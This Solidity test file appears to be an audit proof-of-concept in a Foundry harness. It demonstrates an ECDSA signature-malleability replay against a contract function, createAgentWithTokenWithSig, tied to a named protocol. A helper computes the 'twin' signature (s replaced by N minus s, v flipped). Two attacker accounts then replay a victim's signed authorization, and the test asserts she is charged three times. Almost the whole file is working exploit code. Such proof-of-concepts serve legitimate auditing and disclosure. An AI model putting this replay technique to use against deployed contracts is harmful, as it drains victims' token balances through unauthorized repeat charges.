// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L10_r1 is ExhibitHarness {
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _twin(bytes memory sig) internal pure returns (bytes memory) {
        require(sig.length == 65, "bad sig");
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        bytes32 s2 = bytes32(N - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, s2, v2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();

        address alice = vm.addr(0xA11CE);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        _victim(alice);
        _protocol(address(blueprint));

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";

        // Alice signs authorization for agent creation paid with her tokens
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Legit relayer submits: Alice charged 100e18
        address relayer = makeAddr("relayer");
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(projectId, prop, workerAddress, url, address(mockToken), sig);

        uint256 balAfterFirst = mockToken.balanceOf(alice);
        assertEq(balAfterFirst, 900e18, "first charge failed");

        // Attacker replays with malleable twin signature
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        bytes memory sig2 = _twin(sig);
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(projectId, prop, workerAddress, url, address(mockToken), sig2);

        // L10: second attacker EOA retries same twin in same block
        address attacker2 = makeAddr("attacker2");
        _attacker(attacker2);
        vm.prank(attacker2);
        blueprint.createAgentWithTokenWithSig(projectId, prop, workerAddress, url, address(mockToken), sig2);

        // If malleable replay works, Alice is drained 3x cost
        assertEq(mockToken.balanceOf(alice), 700e18, "malleable replay did not double-charge");
        assertEq(mockToken.balanceOf(feeWallet), 300e18, "fee wallet did not receive drained funds");
    }
}
